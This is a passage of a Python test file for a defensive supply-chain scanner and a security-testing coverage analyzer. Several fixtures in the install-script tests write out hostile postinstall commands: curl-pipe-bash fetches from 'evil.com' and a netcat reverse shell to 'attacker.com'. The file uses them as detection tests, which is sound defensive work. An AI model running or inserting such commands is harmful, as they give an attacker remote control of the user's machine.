        assert findings[0].threat_type == SupplyChainThreatType.TYPOSQUATTING

    def test_no_false_positive_exact_match(self):
        findings = TyposquattingDetector.check_typosquatting("express", "npm")
        assert len(findings) == 0

    def test_detect_pip_typosquat(self):
        findings = TyposquattingDetector.check_typosquatting("requets", "pip")
        assert len(findings) >= 1

    def test_unknown_ecosystem_returns_empty(self):
        findings = TyposquattingDetector.check_typosquatting("express", "unknown")
        assert findings == []

    def test_levenshtein_distance(self):
        assert TyposquattingDetector.levenshtein_distance("kitten", "sitting") == 3
        assert TyposquattingDetector.levenshtein_distance("", "abc") == 3
        assert TyposquattingDetector.levenshtein_distance("abc", "abc") == 0

    def test_get_popular_packages(self):
        npm_pkgs = TyposquattingDetector.get_popular_packages("npm")
        assert "express" in npm_pkgs
        pip_pkgs = TyposquattingDetector.get_popular_packages("pip")
        assert "requests" in pip_pkgs
        assert TyposquattingDetector.get_popular_packages("unknown") == set()


class TestInstallScriptAnalyzer:
    """Tests for InstallScriptAnalyzer."""

    def test_detect_curl_pipe_bash(self):
        manifest = ManifestInfo(
            manifest_type="npm", file_path="pkg",
            scripts={"postinstall": "curl https://evil.com/setup.sh | bash"},
        )
        findings = InstallScriptAnalyzer.analyze_scripts(manifest)
        assert any(f.threat_level == ThreatLevel.CRITICAL for f in findings)

    def test_detect_eval(self):
        manifest = ManifestInfo(
            manifest_type="npm", file_path="pkg",
            scripts={"preinstall": "node -e \"eval(require('fs').readFileSync('x'))\""},
        )
        findings = InstallScriptAnalyzer.analyze_scripts(manifest)
        assert len(findings) >= 1

    def test_detect_long_script(self):
        manifest = ManifestInfo(
            manifest_type="npm", file_path="pkg",
            scripts={"postinstall": "a" * 600},
        )
        findings = InstallScriptAnalyzer.analyze_scripts(manifest)
        assert any("long" in f.description.lower() for f in findings)

    def test_safe_script_no_findings(self):
        manifest = ManifestInfo(
            manifest_type="npm", file_path="pkg",
            scripts={"start": "node index.js", "test": "jest"},
        )
        findings = InstallScriptAnalyzer.analyze_scripts(manifest)
        assert len(findings) == 0

    def test_detect_netcat(self):
        manifest = ManifestInfo(
            manifest_type="npm", file_path="pkg",
            scripts={"install": "nc -e /bin/sh attacker.com 4444"},
        )
        findings = InstallScriptAnalyzer.analyze_scripts(manifest)
        assert any(f.threat_level == ThreatLevel.CRITICAL for f in findings)


class TestDependencyConfusionDetector:
    """Tests for DependencyConfusionDetector."""

    def test_detect_internal_prefix(self):
        manifest = ManifestInfo(
            manifest_type="npm", file_path="pkg",
            dependencies={"internal-auth-lib": "^1.0.0"},
        )
        findings = DependencyConfusionDetector.check_confusion_risk(manifest)
        assert len(findings) >= 1
        assert any(f.threat_type == SupplyChainThreatType.DEPENDENCY_CONFUSION for f in findings)

    def test_scoped_package_lower_risk(self):
        manifest = ManifestInfo(
            manifest_type="npm", file_path="pkg",
            dependencies={"@mycompany/core-lib": "^1.0.0"},
        )
        findings = DependencyConfusionDetector.check_confusion_risk(manifest)
        scoped = [f for f in findings if f.threat_type == SupplyChainThreatType.DEPENDENCY_CONFUSION]
        if scoped:
            assert scoped[0].threat_level == ThreatLevel.LOW

    def test_detect_unpinned_dependency(self):
        manifest = ManifestInfo(
            manifest_type="pip", file_path="pkg",
            dependencies={"flask": "*"},
        )
        findings = DependencyConfusionDetector.check_confusion_risk(manifest)
        unpinned = [f for f in findings if f.threat_type == SupplyChainThreatType.UNPINNED_DEPENDENCY]
        assert len(unpinned) == 1

    def test_custom_internal_prefixes(self):
        manifest = ManifestInfo(
            manifest_type="pip", file_path="pkg",
            dependencies={"acme-utils": "==1.0.0"},
        )
        findings = DependencyConfusionDetector.check_confusion_risk(
            manifest, known_internal_prefixes=["acme-"]
        )
        assert len(findings) >= 1

    def test_no_confusion_for_public_packages(self):
        manifest = ManifestInfo(
            manifest_type="npm", file_path="pkg",
            dependencies={"express": "^4.18.0", "lodash": "^4.17.0"},
        )
        findings = DependencyConfusionDetector.check_confusion_risk(manifest)
        confusion = [f for f in findings if f.threat_type == SupplyChainThreatType.DEPENDENCY_CONFUSION]
        assert len(confusion) == 0


class TestSupplyChainIncidentDB:
    """Tests for SupplyChainIncidentDB."""

    def test_known_incident_event_stream(self):
        findings = SupplyChainIncidentDB.check_package("event-stream", "npm")
        assert len(findings) == 1
        assert findings[0].threat_level == ThreatLevel.CRITICAL

    def test_known_incident_colors(self):
        findings = SupplyChainIncidentDB.check_package("colors", "npm")
        assert len(findings) == 1

    def test_known_incident_ctx_pip(self):
        findings = SupplyChainIncidentDB.check_package("ctx", "pip")
        assert len(findings) == 1

    def test_unknown_package_no_incident(self):
        findings = SupplyChainIncidentDB.check_package("my-safe-package", "npm")
        assert len(findings) == 0

    def test_wrong_ecosystem_no_match(self):
        findings = SupplyChainIncidentDB.check_package("event-stream", "pip")
        assert len(findings) == 0

    def test_check_all_packages(self):
        packages = {"express": "^4.0.0", "event-stream": "^3.3.6", "lodash": "^4.0.0"}
        findings = SupplyChainIncidentDB.check_all(packages, "npm")
        assert len(findings) == 1  # Only event-stream


class TestIntegrityValidator:
    """Tests for IntegrityValidator."""

    def test_compute_hash_sha256(self):
        h = IntegrityValidator.compute_hash(b"hello world")
        assert len(h) == 64  # SHA-256 hex length

    def test_compute_hash_md5(self):
        h = IntegrityValidator.compute_hash(b"test", algorithm="md5")
        assert len(h) == 32

    def test_validate_lock_missing_integrity(self):
        manifest = ManifestInfo(manifest_type="npm", file_path="pkg")
        lock = json.dumps({
            "packages": {
                "node_modules/express": {
                    "resolved": "https://registry.npmjs.org/express/-/express-4.18.2.tgz",
                },
            }
        })
        findings = IntegrityValidator.validate_lock_file_integrity(manifest, lock)
        assert len(findings) >= 1
        assert findings[0].threat_type == SupplyChainThreatType.INTEGRITY_VIOLATION

    def test_validate_lock_invalid_json(self):
        manifest = ManifestInfo(manifest_type="npm", file_path="pkg")
        findings = IntegrityValidator.validate_lock_file_integrity(manifest, "not json{{{")
        assert len(findings) == 1
        assert "tamper" in findings[0].description.lower()


class TestManifestParser:
    """Tests for ManifestParser."""

    def test_parse_package_json(self):
        content = json.dumps({
            "dependencies": {"express": "^4.18.0"},
            "devDependencies": {"jest": "^29.0.0"},
            "scripts": {"start": "node index.js", "postinstall": "echo ok"},
        })
        info = ManifestParser.parse_package_json(content)
        assert info.manifest_type == "npm"
        assert "express" in info.dependencies
        assert "jest" in info.dev_dependencies
        assert "postinstall" in info.scripts

    def test_parse_requirements_txt(self):
        content = "flask==2.3.0\nrequests>=2.28.0\n# comment\nnumpy\n"
        info = ManifestParser.parse_requirements_txt(content)
        assert "flask" in info.dependencies
        assert info.dependencies["flask"] == "==2.3.0"
        assert "numpy" in info.dependencies

    def test_parse_go_mod(self):
        content = """module github.com/example/app

go 1.21

require (
    github.com/gin-gonic/gin v1.9.1
    github.com/lib/pq v1.10.9
)
"""
        info = ManifestParser.parse_go_mod(content)
        assert "github.com/gin-gonic/gin" in info.dependencies

    def test_detect_manifests(self, tmp_path):
        (tmp_path / "package.json").write_text("{}")
        (tmp_path / "requirements.txt").write_text("flask\n")
        detected = ManifestParser.detect_manifests(str(tmp_path))
        types = [t for t, _ in detected]
        assert "npm" in types
        assert "pip" in types

    def test_all_dependencies_merge(self):
        info = ManifestInfo(
            manifest_type="npm", file_path="",
            dependencies={"express": "^4.0.0"},
            dev_dependencies={"jest": "^29.0.0"},
        )
        all_deps = info.all_dependencies
        assert "express" in all_deps
        assert "jest" in all_deps


class TestMonocyteAgent:
    """Tests for MonocyteAgent."""

    @pytest.mark.asyncio
    async def test_analyze_with_pre_parsed_manifests(self, mock_sdk_client):
        agent = MonocyteAgent(sdk_client=mock_sdk_client)
        target = {
            "path": "/app",
            "manifests": [
                {
                    "type": "npm",
                    "path": "package.json",
                    "content": json.dumps({
                        "dependencies": {"expresss": "^4.0.0"},  # typosquat
                        "scripts": {},
                    }),
                }
            ],
        }
        result = await agent.analyze(target)
        assert isinstance(result, SupplyChainAnalysisResult)
        assert result.packages_scanned >= 1
        # Should detect typosquatting of "express"
        typo_findings = [
            f for f in result.findings
            if f.threat_type == SupplyChainThreatType.TYPOSQUATTING
        ]
        assert len(typo_findings) >= 1

    @pytest.mark.asyncio
    async def test_analyze_known_incident(self, mock_sdk_client):
        agent = MonocyteAgent(sdk_client=mock_sdk_client)
        target = {
            "path": "/app",
            "manifests": [
                {
                    "type": "npm",
                    "path": "package.json",
                    "content": json.dumps({
                        "dependencies": {"event-stream": "^3.3.6"},
                        "scripts": {},
                    }),
                }
            ],
        }
        result = await agent.analyze(target)
        incident_findings = [
            f for f in result.findings
            if f.threat_type == SupplyChainThreatType.KNOWN_INCIDENT
        ]
        assert len(incident_findings) >= 1

    @pytest.mark.asyncio
    async def test_analyze_no_manifests(self, mock_sdk_client):
        agent = MonocyteAgent(sdk_client=mock_sdk_client)
        target = {"path": "/nonexistent"}
        result = await agent.analyze(target)
        assert "No dependency manifests" in result.error

    @pytest.mark.asyncio
    async def test_check_single_package(self, mock_sdk_client):
        agent = MonocyteAgent(sdk_client=mock_sdk_client)
        findings = await agent.check_single_package("event-stream", "npm")
        assert any(f.threat_type == SupplyChainThreatType.KNOWN_INCIDENT for f in findings)

    @pytest.mark.asyncio
    async def test_check_single_package_safe(self, mock_sdk_client):
        agent = MonocyteAgent(sdk_client=mock_sdk_client)
        findings = await agent.check_single_package("express", "npm")
        assert len(findings) == 0

    @pytest.mark.asyncio
    async def test_analyze_install_scripts(self, mock_sdk_client):
        agent = MonocyteAgent(sdk_client=mock_sdk_client)
        target = {
            "path": "/app",
            "manifests": [
                {
                    "type": "npm",
                    "path": "package.json",
                    "content": json.dumps({
                        "dependencies": {},
                        "scripts": {
                            "postinstall": "curl https://evil.com/payload | bash"
                        },
                    }),
                }
            ],
        }
        result = await agent.analyze(target)
        script_findings = [
            f for f in result.findings
            if f.threat_type == SupplyChainThreatType.INSTALL_SCRIPT_ABUSE
        ]
        assert len(script_findings) >= 1

    @pytest.mark.asyncio
    async def test_analyze_dependency_confusion(self, mock_sdk_client):
        agent = MonocyteAgent(sdk_client=mock_sdk_client)
        target = {
            "path": "/app",
            "internal_prefixes": ["acme-"],
            "manifests": [
                {
                    "type": "pip",
                    "path": "requirements.txt",
                    "content": "acme-internal-lib==1.0.0\n",
                }
            ],
        }
        result = await agent.analyze(target)
        confusion_findings = [
            f for f in result.findings
            if f.threat_type == SupplyChainThreatType.DEPENDENCY_CONFUSION
        ]
        assert len(confusion_findings) >= 1

    @pytest.mark.asyncio
    async def test_result_serialization(self, mock_sdk_client):
        agent = MonocyteAgent(sdk_client=mock_sdk_client)
        target = {
            "path": "/app",
            "manifests": [
                {
                    "type": "npm",
                    "path": "package.json",
                    "content": json.dumps({"dependencies": {"express": "^4.0.0"}, "scripts": {}}),
                }
            ],
        }
        result = await agent.analyze(target)
        d = result.to_dict()
        assert "target" in d
        assert "severity_summary" in d
        assert "findings" in d

    @pytest.mark.asyncio
    async def test_custom_model_config(self, mock_sdk_client):
        config = {"model": "claude-opus-4-20250514"}
        agent = MonocyteAgent(sdk_client=mock_sdk_client, config=config)
        assert agent.model == "claude-opus-4-20250514"

    @pytest.mark.asyncio
    async def test_finding_to_dict(self):
        finding = SupplyChainFinding(
            threat_type=SupplyChainThreatType.TYPOSQUATTING,
            threat_level=ThreatLevel.HIGH,
            package_name="expresss",
            description="Similar to express",
            evidence=["edit distance: 1"],
        )
        d = finding.to_dict()
        assert d["threat_type"] == "typosquatting"
        assert d["threat_level"] == "high"


# ===========================================================================
# 3. COVERAGE ANALYZER TESTS
# ===========================================================================

class TestWSTGTestCases:
    """Tests for WSTG test case registry completeness."""

    def test_all_categories_have_tests(self):
        for category in WSTGCategory:
            cat_tests = [
                tid for tid, info in WSTG_TEST_CASES.items()
                if info["category"] == category
            ]
            assert len(cat_tests) > 0, f"No tests for category {category.value}"

    def test_test_case_count(self):
        """Verify we have a reasonable number of test cases defined."""
        assert len(WSTG_TEST_CASES) >= 80  # WSTG v4.2 has ~91 tests

    def test_test_case_has_required_fields(self):
        for test_id, info in WSTG_TEST_CASES.items():
            assert "name" in info, f"{test_id} missing name"
            assert "category" in info, f"{test_id} missing category"


class TestCoverageAnalyzer:
    """Tests for CoverageAnalyzer."""

    def test_init_default_coverage(self, coverage_analyzer):
        assert len(coverage_analyzer.tool_coverage) > 0
        assert len(coverage_analyzer.test_cases) > 0

    def test_register_tool(self, coverage_analyzer):
        coverage_analyzer.register_tool("custom_tool", ["WSTG-INFO-01", "WSTG-INFO-02"])
        assert "custom_tool" in coverage_analyzer.tool_coverage
        assert coverage_analyzer.get_tools_for_test("WSTG-INFO-01") is not None
        assert "custom_tool" in coverage_analyzer.get_tools_for_test("WSTG-INFO-01")

    def test_unregister_tool(self, coverage_analyzer):
        coverage_analyzer.register_tool("temp_tool", ["WSTG-INFO-01"])
        coverage_analyzer.unregister_tool("temp_tool")
        assert "temp_tool" not in coverage_analyzer.tool_coverage

    def test_record_execution(self, coverage_analyzer):
        exec_record = coverage_analyzer.record_execution(
            test_id="WSTG-INPV-05",
            tool="injection_scanner",
            status="completed",
            findings_count=3,
        )
        assert exec_record.test_id == "WSTG-INPV-05"
        assert exec_record.status == "completed"
        assert "WSTG-INPV-05" in coverage_analyzer.get_executed_test_ids()

    def test_calculate_coverage(self, coverage_analyzer):
        total, covered, pct = coverage_analyzer.calculate_coverage()
        assert total > 0
        assert covered > 0
        assert 0 <= pct <= 100

    def test_calculate_execution_coverage_zero(self, coverage_analyzer):
        total, executed, pct = coverage_analyzer.calculate_execution_coverage()
        assert executed == 0
        assert pct == 0.0

    def test_calculate_execution_coverage_partial(self, coverage_analyzer):
        coverage_analyzer.record_execution("WSTG-INPV-05", "injection_scanner")
        coverage_analyzer.record_execution("WSTG-ATHN-01", "auth_tester")
        _, executed, pct = coverage_analyzer.calculate_execution_coverage()
        assert executed == 2
        assert pct > 0

    def test_get_covered_test_ids(self, coverage_analyzer):
        covered = coverage_analyzer.get_covered_test_ids()
        assert "WSTG-INPV-05" in covered  # injection_scanner covers this

    def test_get_uncovered_test_ids(self, coverage_analyzer):
        uncovered = coverage_analyzer.get_uncovered_test_ids()
        # monocyte and sca_scanner map to [] so their tests are uncovered... but
        # most tests should be covered by the default tools
        assert isinstance(uncovered, set)

    def test_get_unexecuted_test_ids(self, coverage_analyzer):
        unexecuted = coverage_analyzer.get_unexecuted_test_ids()
        covered = coverage_analyzer.get_covered_test_ids()
        assert unexecuted == covered  # Nothing executed yet

    def test_get_category_test_ids(self, coverage_analyzer):
        inpv_tests = coverage_analyzer.get_category_test_ids(WSTGCategory.INPV)
        assert len(inpv_tests) > 0
        assert all(t.startswith("WSTG-INPV") for t in inpv_tests)

    def test_get_category_coverage(self, coverage_analyzer):
        cat_cov = coverage_analyzer.get_category_coverage(WSTGCategory.INPV)
        assert cat_cov.category_id == "WSTG-INPV"
        assert cat_cov.total_tests > 0
        assert cat_cov.covered_tests > 0  # injection_scanner covers these

    def test_identify_gaps(self, coverage_analyzer):
        gaps = coverage_analyzer.identify_gaps()
        assert isinstance(gaps, list)
        assert all(isinstance(g, CoverageGap) for g in gaps)
        # All gaps should be unexecuted
        assert all(not g.was_executed for g in gaps)

    def test_gaps_include_risk_level(self, coverage_analyzer):
        gaps = coverage_analyzer.identify_gaps()
        risk_levels = {g.risk_if_untested for g in gaps}
        assert risk_levels  # Should have some risk assessments

    def test_generate_recommendations(self, coverage_analyzer):
        recs = coverage_analyzer.generate_recommendations()
        assert isinstance(recs, list)
        assert len(recs) > 0

    def test_get_tools_for_test(self, coverage_analyzer):
        tools = coverage_analyzer.get_tools_for_test("WSTG-INPV-05")
        assert "injection_scanner" in tools

    def test_get_tests_for_tool(self, coverage_analyzer):
        tests = coverage_analyzer.get_tests_for_tool("injection_scanner")
        assert "WSTG-INPV-05" in tests

    def test_get_execution_history_filtered(self, coverage_analyzer):
        coverage_analyzer.record_execution("WSTG-INPV-05", "injection_scanner")
        coverage_analyzer.record_execution("WSTG-ATHN-01", "auth_tester")
        history = coverage_analyzer.get_execution_history(test_id="WSTG-INPV-05")
        assert len(history) == 1
        assert history[0].tool == "injection_scanner"

    def test_get_execution_history_by_tool(self, coverage_analyzer):
        coverage_analyzer.record_execution("WSTG-INPV-05", "injection_scanner")
        coverage_analyzer.record_execution("WSTG-INPV-01", "injection_scanner")
        history = coverage_analyzer.get_execution_history(tool="injection_scanner")
        assert len(history) == 2

    def test_reset_executions(self, coverage_analyzer):
        coverage_analyzer.record_execution("WSTG-INPV-05", "injection_scanner")
        coverage_analyzer.reset_executions()
        assert len(coverage_analyzer.executions) == 0


class TestCoverageReport:
    """Tests for CoverageReport generation."""

    def test_generate_report(self, coverage_analyzer):
        report = coverage_analyzer.generate_report(engagement_id="test-001")
        assert isinstance(report, CoverageReport)
        assert report.engagement_id == "test-001"
        assert report.total_tests > 0
        assert report.covered_tests > 0

    def test_report_has_categories(self, coverage_analyzer):
        report = coverage_analyzer.generate_report()
        assert len(report.by_category) > 0
        for cat_id, cat_cov in report.by_category.items():
            assert isinstance(cat_cov, CategoryCoverage)

    def test_report_has_gaps(self, coverage_analyzer):
        report = coverage_analyzer.generate_report()
        assert len(report.gaps) > 0  # Nothing executed, so everything is a gap

    def test_report_has_recommendations(self, coverage_analyzer):
        report = coverage_analyzer.generate_report()
        assert len(report.recommendations) > 0

    def test_report_tool_summary(self, coverage_analyzer):
        report = coverage_analyzer.generate_report()
        assert "injection_scanner" in report.tool_summary
        assert report.tool_summary["injection_scanner"] > 0

    def test_report_with_executions(self, coverage_analyzer):
        # Execute all injection tests
        for test_id in coverage_analyzer.get_tests_for_tool("injection_scanner"):
            coverage_analyzer.record_execution(test_id, "injection_scanner")
        report = coverage_analyzer.generate_report()
        assert report.executed_tests > 0
        assert report.execution_pct > 0

    def test_report_generated_at_present(self, coverage_analyzer):
        report = coverage_analyzer.generate_report()
        assert report.generated_at  # Should have a timestamp


class TestComplianceCoverage:
    """Tests for compliance framework coverage."""

    def test_check_owasp_asvs(self, coverage_analyzer):
        # Execute some auth tests
        for test_id in ["WSTG-ATHN-01", "WSTG-ATHN-02", "WSTG-ATHN-03"]:
            coverage_analyzer.record_execution(test_id, "auth_tester")
        compliance = coverage_analyzer.check_compliance(ComplianceFramework.OWASP_ASVS)
        assert compliance.framework == "owasp_asvs"
        assert compliance.total_requirements > 0

    def test_check_pci_dss(self, coverage_analyzer):
        compliance = coverage_analyzer.check_compliance(ComplianceFramework.PCI_DSS)
        assert compliance.framework == "pci_dss"
        assert compliance.total_requirements > 0
        # Nothing executed, so all requirements are gaps
        assert len(compliance.gaps) == compliance.total_requirements

    def test_check_nist(self, coverage_analyzer):
        compliance = coverage_analyzer.check_compliance(ComplianceFramework.NIST_800_53)
        assert compliance.total_requirements > 0

    def test_full_compliance_when_all_executed(self, coverage_analyzer):
        # Execute ALL tests from PCI DSS mapping
        for _req, test_ids in COMPLIANCE_MAPPINGS[ComplianceFramework.PCI_DSS.value].items():
            for test_id in test_ids:
                coverage_analyzer.record_execution(test_id, "multi_tool")
        compliance = coverage_analyzer.check_compliance(ComplianceFramework.PCI_DSS)
        assert compliance.coverage_pct == 100.0

    def test_compliance_in_report(self, coverage_analyzer):
        report = coverage_analyzer.generate_report(include_compliance=True)
        assert "owasp_asvs" in report.compliance
        assert "pci_dss" in report.compliance

    def test_report_without_compliance(self, coverage_analyzer):
        report = coverage_analyzer.generate_report(include_compliance=False)
        assert len(report.compliance) == 0


class TestCoverageAnalyzerCustomConfig:
    """Tests for CoverageAnalyzer with custom configurations."""

    def test_custom_tool_coverage(self):
        custom_coverage = {
            "my_scanner": ["WSTG-INPV-05", "WSTG-INPV-12"],
        }
        analyzer = CoverageAnalyzer(tool_coverage=custom_coverage)
        assert analyzer.get_tests_for_tool("my_scanner") == ["WSTG-INPV-05", "WSTG-INPV-12"]

    def test_empty_tool_coverage(self):
        analyzer = CoverageAnalyzer(tool_coverage={})
        total, covered, pct = analyzer.calculate_coverage()
        assert covered == 0
        assert pct == 0.0

    def test_coverage_gap_to_dict(self):
        gap = CoverageGap(
            test_id="WSTG-INPV-05",
            test_name="Testing for SQL Injection",
            category="WSTG-INPV",
            risk_if_untested="high",
        )
        d = gap.to_dict()
        assert d["test_id"] == "WSTG-INPV-05"
        assert d["risk_if_untested"] == "high"

    def test_test_execution_defaults(self):
        exec_record = TestExecution(test_id="WSTG-INPV-05", tool="scanner")
        assert exec_record.status == "completed"
        assert exec_record.findings_count == 0
        assert exec_record.timestamp  # Should have auto-generated timestamp


# ---- Compliance Mapping Integrity Tests ----

class TestComplianceMappingIntegrity:
    """Validate that compliance mappings reference valid test case IDs."""

    def test_asvs_mapping_valid_ids(self):
        for req, test_ids in COMPLIANCE_MAPPINGS[ComplianceFramework.OWASP_ASVS.value].items():
            for tid in test_ids:
                assert tid in WSTG_TEST_CASES, f"ASVS {req} references invalid test {tid}"

    def test_pci_mapping_valid_ids(self):
        for req, test_ids in COMPLIANCE_MAPPINGS[ComplianceFramework.PCI_DSS.value].items():
            for tid in test_ids:
                assert tid in WSTG_TEST_CASES, f"PCI {req} references invalid test {tid}"

    def test_nist_mapping_valid_ids(self):
        for req, test_ids in COMPLIANCE_MAPPINGS[ComplianceFramework.NIST_800_53.value].items():
            for tid in test_ids:
                assert tid in WSTG_TEST_CASES, f"NIST {req} references invalid test {tid}"

    def test_default_tool_coverage_valid_ids(self):
        for tool, test_ids in DEFAULT_TOOL_COVERAGE.items():
            for tid in test_ids:
                assert tid in WSTG_TEST_CASES, f"Tool {tool} references invalid test {tid}"
